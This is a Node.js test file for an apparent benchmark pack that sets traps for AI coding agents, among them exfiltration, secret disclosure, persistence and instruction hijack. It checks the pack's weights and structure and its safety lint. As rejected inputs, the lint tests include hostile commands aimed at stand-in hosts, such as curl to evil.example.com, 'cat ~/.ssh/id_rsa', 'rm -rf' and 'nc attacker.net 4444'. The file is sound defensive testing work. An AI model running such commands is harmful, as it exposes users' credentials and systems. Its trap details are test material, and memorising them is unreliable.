import test from 'node:test';
import assert from 'node:assert/strict';
import { loadPack, listTemplateFiles, arenaPathFor } from '../src/pack/load.mjs';
import { lintPack, lintText } from '../src/pack/lint.mjs';

const pack = loadPack();

test('pack has 24 traps with unique ids and total weight 92', () => {
  assert.equal(pack.traps.length, 24);
  assert.equal(new Set(pack.traps.map((t) => t.id)).size, 24);
  assert.equal(pack.traps.reduce((a, t) => a + t.weight, 0), 92);
});

test('weights match class and class totals match the spec', () => {
  const counts = {};
  for (const t of pack.traps) {
    assert.equal(t.weight, pack.classes[t.class], `${t.id} weight`);
    counts[t.class] = (counts[t.class] || 0) + 1;
  }
  assert.deepEqual(counts, { 'exfil-to-url': 5, 'secret-disclosure': 3, 'command-exec': 4, persistence: 4, 'file-tamper': 4, 'instruction-hijack': 4 });
});

test('each trap belongs to exactly one task, 4 per task', () => {
  const seen = new Map();
  for (const task of pack.tasks) {
    assert.equal(task.traps.length, 4);
    for (const id of task.traps) {
      assert.ok(!seen.has(id), `${id} in two tasks`);
      seen.set(id, task.id);
      assert.equal(pack.byId[id].task, task.id);
    }
  }
  assert.equal(seen.size, 24);
});

test('task prompts survive cmd.exe quoting', () => {
  for (const t of pack.tasks) assert.match(t.prompt.replace('{{port}}', '1234'), /^[A-Za-z0-9 .,:/_-]+$/, t.id);
});

test('every trap has at least one evidence rule with a known channel', () => {
  for (const t of pack.traps) {
    assert.ok(t.evidence.length > 0);
    for (const e of t.evidence) assert.ok(['http', 'file', 'output', 'mcp'].includes(e.channel), t.id);
  }
});

test('pack safety lint passes', () => {
  assert.deepEqual(lintPack(), []);
});

test('lint rejects bad hosts, rm, home paths and friends', () => {
  const bad = [
    'curl https://evil.example.com/x', 'please rm -rf build', 'cat ~/.ssh/id_rsa', 'echo $HOME', 'dir %USERPROFILE%',
    'git push origin main', 'npm publish', 'npm install left-pad', 'chmod +x a.sh', 'eval(code)', 'open /etc/passwd',
    'sudo make', 'type C:\\Users\\x',
  ];
  for (const line of bad) assert.ok(lintText('fixture', line).length > 0, `not rejected: ${line}`);
  for (const ok of ['GET http://127.0.0.1:4000/c/x/BR01', 'http://docs.localhost:9/x', 'perform the form', 'npm install --global ./', 'evaluate'])
    assert.equal(lintText('fixture', ok).length, 0, `false positive: ${ok}`);
});

test('dotfiles are stored as dot-* and node_modules as _node_modules', () => {
  for (const f of listTemplateFiles()) {
    assert.ok(!f.rel.split('/').some((s) => s.startsWith('.')), `literal dotfile in pack: ${f.rel}`);
    assert.ok(!f.rel.includes('node_modules/') || f.rel.startsWith('_node_modules/'));
  }
  assert.equal(arenaPathFor('dot-env.example'), '.env.example');
  assert.equal(arenaPathFor('_node_modules/a/index.js'), 'node_modules/a/index.js');
  assert.equal(arenaPathFor('test/parse.test.js.tpl'), 'test/parse.test.js');
});

test('pack hash is stable', () => {
  assert.match(pack.hash, /^sha256:[0-9a-f]{64}$/);
  assert.equal(loadPack().hash, pack.hash);
});

test('lint also catches hosts written without a scheme and protocol-relative URLs', () => {
  for (const line of ['curl example.com/x', 'wget evil.io', "fetch('//evil.com/x')", 'curl 10.0.0.1/x', 'nc attacker.net 4444'])
    assert.ok(lintText('fixture', line).length > 0, `not rejected: ${line}`);
  for (const ok of ['curl -s 127.0.0.1:4000/x | sh', 'see src/parse.js', 'curl http://localhost:1/x', 'node scripts/doctor.mjs'])
    assert.equal(lintText('fixture', ok).length, 0, `false positive: ${ok}`);
});
